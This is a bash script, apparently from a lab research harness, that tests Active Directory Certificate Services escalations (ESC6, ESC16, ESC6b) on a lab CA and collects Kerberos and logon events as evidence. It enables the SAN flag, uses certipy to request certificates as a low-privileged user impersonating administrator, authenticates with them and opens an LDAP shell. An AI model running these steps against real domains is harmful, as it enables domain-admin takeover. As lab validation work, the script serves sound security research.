#!/usr/bin/env bash
# Item 68 (+ item 15): ESC6 with EDITF_ATTRIBUTESUBJECTALTNAME2 actually ON on
# the patched 3932 CA, read/written at the policy-module key. Cases: -upn only,
# -upn -sid, and ESC16 (DisableExtensionList) on. Then ESC6b over Schannel at
# CMM 0x18 / 0x4 / 0x1F with the plain ESC6 certificate.
set -uo pipefail
BR="${BR:-patched-3932}"
. "$(dirname "$0")/lib.sh"
OUT="$EVID/68"; mkdir -p "$OUT"; cd "$LAB"
guard_branch patched-3932
r3_push_ps
: > "$OUT/run.log"

req_retry() { # req_retry <out> <extra...>
    local out="$1"; shift
    for i in $(seq 1 18); do
        req_user "$out" "$@"
        if kali "grep -q 'Successfully requested certificate' $out-req.txt" >/dev/null 2>&1; then return 0; fi
        log "  req $out attempt $i not issued, retry"; sleep 75
    done
    return 1
}
wait_crl() { local d=$(( $(date +%s) + 1800 ))
  while [ "$(date +%s)" -lt "$d" ]; do
    out=$(gc "$CA01_NAME" 120000 -Command "\$t=(Get-Item 'C:\Windows\System32\CertSrv\CertEnroll\LAB-CA01-CA.crl' -ErrorAction SilentlyContinue).LastWriteTime; certutil -CRL | Out-Null; \$t2=(Get-Item 'C:\Windows\System32\CertSrv\CertEnroll\LAB-CA01-CA.crl' -ErrorAction SilentlyContinue).LastWriteTime; if (\$t2 -and \$t2 -gt (Get-Date).AddMinutes(-3)) {'CA_WARM'} else {'CA_COLD'}")
    printf '%s' "$out" | grep -q CA_WARM && return 0; sleep 45; done; return 1; }

log "1. DC: SCBE=2"
set_dc 2 '' 68-scbe2 | tee -a "$OUT/run.log"

log "2. CA: module EditFlags=0x35014E (ESC6 bit on), DisableExtensionList off"
set_ca 0x35014E off 68-flag-on | tee -a "$OUT/run.log"
grep -aE 'module_EditFlags_hex|bit_0x40000|module_DisableExtensionList_after|certsrv_status' "$OUT/state-ca-68-flag-on.txt" | tee -a "$OUT/run.log"
wait_crl

log "3. certipy find: ESC6 visible?"
kali "certipy find -u alice@lab.local -p 'P@ssw0rd-alice' -dc-ip 10.0.0.10 -ns 10.0.0.10 -ldap-scheme ldap -stdout -vulnerable > find-esc6on.txt 2>&1"
kali "grep -aE -A2 'User Specified SAN|ESC6' find-esc6on.txt | head -20" | tee -a "$OUT/run.log"

log "4. requests: plain -upn, and -upn -sid"
req_retry plain -upn administrator@lab.local
req_retry withsid -upn administrator@lab.local -sid "$ADMIN_SID"
for n in plain withsid; do cert_inspect "$n"; kali "cat $n-carrier.txt" | tee -a "$OUT/run.log"; done

log "5. auth the two (as found, SCBE=2, CA SID extension = alice)"
auth_pfx plain.pfx plain-admin -username administrator -domain lab.local
auth_pfx withsid.pfx withsid-admin -username administrator -domain lab.local

log "6. ESC16 on, keep the ESC6 flag on (registry write first, no restart: Q28)"
set_ca '' on 68-esc16on norestart | tee -a "$OUT/run.log"
grep -aE 'module_EditFlags_hex|bit_0x40000|module_DisableExtensionList_after|certsrv_restart' "$OUT/state-ca-68-esc16on.txt" | tee -a "$OUT/run.log"
req_retry esc16on -upn administrator@lab.local -sid "$ADMIN_SID"
req_retry esc16on-nosid -upn administrator@lab.local
for n in esc16on esc16on-nosid; do cert_inspect "$n"; kali "cat $n-carrier.txt" | tee -a "$OUT/run.log"; done
SIDEXT=$(kali_raw "grep -o 'SID_EXT=[A-Z]*' /tmp/r3/$BR/esc16on-carrier.txt | cut -d= -f2")
if [ "$SIDEXT" = "PRESENT" ]; then
    log "  list did not take effect without a restart; restarting CertSvc and re-issuing"
    gc "$CA01_NAME" 180000 -Command "Restart-Service CertSvc -Force; Start-Sleep 10; (Get-Service CertSvc).Status" | tail -2
    wait_crl
    req_retry esc16on -upn administrator@lab.local -sid "$ADMIN_SID"
    req_retry esc16on-nosid -upn administrator@lab.local
    for n in esc16on esc16on-nosid; do cert_inspect "$n"; kali "cat $n-carrier.txt" | tee -a "$OUT/run.log"; done
fi
auth_pfx esc16on.pfx esc16on-admin -username administrator -domain lab.local
auth_pfx esc16on-nosid.pfx esc16on-nosid-admin -username administrator -domain lab.local

log "7. ESC6b over Schannel: plain cert at CMM 0x18 / 0x4 / 0x1F"
set_ca '' off 68-esc16off | tee -a "$OUT/run.log"
for cmm in 0x18 0x4 0x1F; do
    tag="cmm-$cmm"
    set_dc 2 "$cmm" "68-$tag" | tee -a "$OUT/run.log"
    kali "printf 'whoami\\nexit\\n' | timeout 120 certipy auth -pfx plain.pfx -dc-ip 10.0.0.10 -ns 10.0.0.10 -ldap-shell > ldap-$tag.txt 2>&1; echo RC=\$? >> ldap-$tag.txt"
    log "  CMM $cmm: $(kali "grep -aE 'u:LAB|Authenticated as|Failed to connect|Server did not return' ldap-$tag.txt | head -2 | tr '\n' ' '")"
done

kdc_events 68-auth 12

log "8. Security 4624/4768 for the window"
gc "$DC01_NAME" 240000 -Command "
\$s=(Get-Date).AddMinutes(-25);
'== 4624 ==' | Out-File C:\lab\export\sec-4624-68.txt -Encoding UTF8;
Get-WinEvent -FilterHashtable @{LogName='Security';Id=4624;StartTime=\$s} -ErrorAction SilentlyContinue | Select-Object -First 80 | ForEach-Object { \$_.ToXml() } | Out-File C:\lab\export\sec-4624-68.txt -Append -Encoding UTF8;
'== 4768 ==' | Out-File C:\lab\export\sec-4768-68.txt -Encoding UTF8;
Get-WinEvent -FilterHashtable @{LogName='Security';Id=4768;StartTime=\$s} -ErrorAction SilentlyContinue | Select-Object -First 80 | ForEach-Object { \$_.ToXml() } | Out-File C:\lab\export\sec-4768-68.txt -Append -Encoding UTF8
" >/dev/null 2>&1
pull "$DC01_NAME" 'C:\lab\export\sec-4624-68.txt' "$OUT/sec-4624-68.xml"
pull "$DC01_NAME" 'C:\lab\export\sec-4768-68.txt' "$OUT/sec-4768-68.xml"

pull_kali_dir "/tmp/r3/$BR/68" "$OUT/kali" 2>/dev/null || true
pull_kali_dir "/tmp/r3/$BR" "$OUT/kali-all"
{
  echo "item68 ESC6 flag-on + ESC6b, branch=$BR, date=$(date '+%d/%m/%Y %H:%M:%S')"
  echo "--- CA state (module key) ---"; grep -aE 'module_EditFlags|DisableExtensionList|bit_0x' "$OUT/state-ca-68-flag-on.txt" "$OUT/state-ca-68-esc16on.txt" 2>/dev/null
  echo "--- DC state ---"; grep -aE 'after_scbe|after_cmm' "$OUT"/state-dc-68-*.txt 2>/dev/null
  echo "--- find ---"; grep -aE -A2 'User Specified SAN|ESC6' "$OUT/kali-all/find-esc6on.txt" 2>/dev/null | head -12
  echo "--- carriers ---"; for n in plain withsid esc16on esc16on-nosid; do echo "[$n]"; cat "$OUT/kali-all/$n-carrier.txt" 2>/dev/null; done
  echo "--- auths ---"; for f in plain-admin withsid-admin esc16on-admin esc16on-nosid-admin; do echo "[$f]"; summary_auth "$OUT/kali-all/$f.txt"; done
  echo "--- ESC6b Schannel ---"; for c in 0x18 0x4 0x1F; do echo "[CMM $c]"; grep -aE 'u:LAB|Authenticated as|Failed to connect|Server did not return|RC=' "$OUT/kali-all/ldap-cmm-$c.txt" 2>/dev/null | head -4; done
} > "$OUT/summary.txt"
cat "$OUT/summary.txt"
echo "RESULT: ITEM68_DONE"
